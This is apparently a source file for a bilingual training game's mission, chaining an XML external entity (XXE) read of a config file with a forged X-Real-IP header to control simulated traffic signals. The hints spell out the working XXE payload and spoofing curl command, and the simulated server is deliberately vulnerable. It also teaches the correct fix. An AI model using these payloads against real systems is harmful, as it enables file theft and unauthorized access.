import { got } from '../steps';
import { badJson, setPhase } from '../common';
import { resolve } from '../../net/files';
import { json, notFound, readBody, text } from '../../net/http';
import { readXml } from '../../net/xml';
import type { Mission } from '../types';

const KEY = 'krm-ore-9120';

const FILES: Record<string, string> = {
  '/srv/import/app.conf': `# timetable import and signals
signals_url = http://signals.kremen.test/signals/M-01
api_key     = ${KEY}
# the signals service serves the inner network only: 10.8.0.0/16
# it takes the address from X-Real-IP, the proxy sets it`,
  '/etc/hostname': 'import-1',
  '/etc/passwd': 'root:x:0:0:root:/root:/bin/sh\nimport:x:101:101::/srv/import:/bin/false',
};

export const timetable: Mission = {
  id: 'timetable',
  title: { en: 'Timetable with a footnote', ru: 'Расписание со сноской' },
  weakness: { name: { en: 'XXE, then a forged address', ru: 'XXE, затем поддельный адрес' }, cwe: 611 },
  chain: [
    { name: { en: 'XML external entities (XXE)', ru: 'Внешние сущности XML (XXE)' }, cwe: 611 },
    { name: { en: 'Trust in a client-supplied address', ru: 'Доверие к адресу, который прислал клиент' }, cwe: 290 },
  ],
  brief: {
    en: 'Bus companies send their timetables as XML, the format of serious people. The import page answers with what it has understood. The signal service wants a key and accepts only its own network.',
    ru: 'Автобусные компании присылают расписания в XML, формате серьёзных людей. Страница импорта отвечает тем, что поняла. Служба светофоров требует ключ и принимает только свою сеть.',
  },
  known: [
    {
      en: `Import: {{curl -d '<route><name>Bus 5</name><stop>Smelter</stop></route>' http://import.kremen.test/routes}}`,
      ru: `Импорт: {{curl -d '<route><name>Bus 5</name><stop>Smelter</stop></route>' http://import.kremen.test/routes}}`,
    },
    { en: 'Signals: POST {{http://signals.kremen.test/signals/M-30}}', ru: 'Светофоры: POST {{http://signals.kremen.test/signals/M-30}}' },
  ],
  hints: [
    {
      en: 'XML can define its own abbreviations, and an abbreviation may stand for a whole file. Send something broken first: the error names a path.',
      ru: 'XML умеет вводить свои сокращения, и за сокращением может стоять целый файл. Сначала пришли что-нибудь сломанное: ошибка назовёт путь.',
      done: got(/started from \/srv\/import/),
    },
    {
      en: `{{curl -d '<!DOCTYPE r [<!ENTITY f SYSTEM "file:///srv/import/app.conf">]><route><name>&f;</name></route>' http://import.kremen.test/routes}} reads the settings. Read the comments in them too.`,
      ru: `{{curl -d '<!DOCTYPE r [<!ENTITY f SYSTEM "file:///srv/import/app.conf">]><route><name>&f;</name></route>' http://import.kremen.test/routes}} прочитает настройки. Комментарии в них тоже прочитай.`,
      done: got(/api_key\s+= /),
    },
    {
      en: 'You have the key. The comment in the settings also says whom the service believes, and how it learns the address: {{X-Real-IP}}.',
      ru: 'Ключ у тебя есть. А в комментарии к настройкам сказано, кому верит служба и откуда она узнаёт адрес: {{X-Real-IP}}.',
    },
    {
      en: `{{curl -H "X-Api-Key: ${KEY}" -H "X-Real-IP: 10.8.0.7" -d '{"phase":"EW"}' http://signals.kremen.test/signals/M-30}}`,
      ru: `{{curl -H "X-Api-Key: ${KEY}" -H "X-Real-IP: 10.8.0.7" -d '{"phase":"EW"}' http://signals.kremen.test/signals/M-30}}`,
    },
  ],
  route: ['E4', 'M-30', 'M-24', 'M-18', 'M-12', 'M-11', 'M-10', 'M-04', 'N3'],
  from: { kind: 'depot', name: { en: 'Coach park', ru: 'Автовокзал' } },
  to: { kind: 'hotel', name: { en: 'Hotel', ru: 'Гостиница' } },
  seed: 1,
  lesson: {
    en: 'The parser did what the standard says. XML also hides inside .docx, .svg, SOAP and SAML, so an upload of pictures may be an XML import. And the comment in the settings was worth as much as the key.',
    ru: 'Парсер сделал то, что велит стандарт. XML прячется и внутри .docx, .svg, SOAP и SAML, так что загрузка картинок может оказаться импортом XML. А комментарий в настройках стоил не меньше ключа.',
  },
  fix: {
    ask: { en: 'What goes into the import?', ru: 'Что поправить в импорте?' },
    options: [
      {
        code: `if (xml.includes('file://')) return badRequest()`,
        why: {
          en: 'http://, php://, a bare path, or the same word in UTF-16.',
          ru: 'http://, php://, просто путь или то же самое слово в UTF-16.',
        },
      },
      {
        code: `chmod 600 /srv/import/app.conf`,
        why: {
          en: 'The import itself has to read this file, and it is the import that opens it for you.',
          ru: 'Этот файл должен читать сам импорт, а он его тебе и открывает.',
        },
      },
      {
        code: `const parser = new XmlParser({
  doctype: 'forbid',       // no DOCTYPE at all
  externalEntities: false,
})`,
        ok: true,
        why: {
          en: 'A timetable never needs a DOCTYPE. The signal service should take the address from the connection, not from a header.',
          ru: 'Расписанию DOCTYPE не нужен никогда. А службе светофоров пора брать адрес из соединения, а не из заголовка.',
        },
      },
    ],
  },
  create: () => ({
    hosts: {
      'import.kremen.test': (req) => {
        if (req.path !== '/routes') return notFound();
        if (req.method !== 'POST') return json(405, { error: 'use POST with an XML body' });
        try {
          const found = readXml(req.body, (uri) => FILES[resolve(uri.replace(/^file:\/\//, ''))] ?? null);
          return text(200, `Imported.\nname: ${found.name ?? '(none)'}\nstop: ${found.stop ?? '(none)'}`);
        } catch (e) {
          return text(400, `Import failed: ${(e as Error).message}\n  reader started from /srv/import with app.conf`);
        }
      },
      'signals.kremen.test': (req, ctx) => {
        const m = /^\/signals\/(M-\d\d)$/.exec(req.path);
        if (!m) return notFound();
        if (req.method !== 'POST') return json(405, { error: 'use POST {"phase": "NS" | "EW"}' });
        if (req.headers['x-api-key'] !== KEY) return json(401, { error: 'X-Api-Key is missing or wrong' });
        const ip = req.headers['x-real-ip'] ?? '198.51.100.23';
        if (!/^10\.8\.\d{1,3}\.\d{1,3}$/.test(ip)) return json(403, { error: `${ip} is not in the inner network` });
        const body = readBody(req);
        return body ? setPhase(ctx, m[1], body.phase) : badJson();
      },
    },
  }),
};
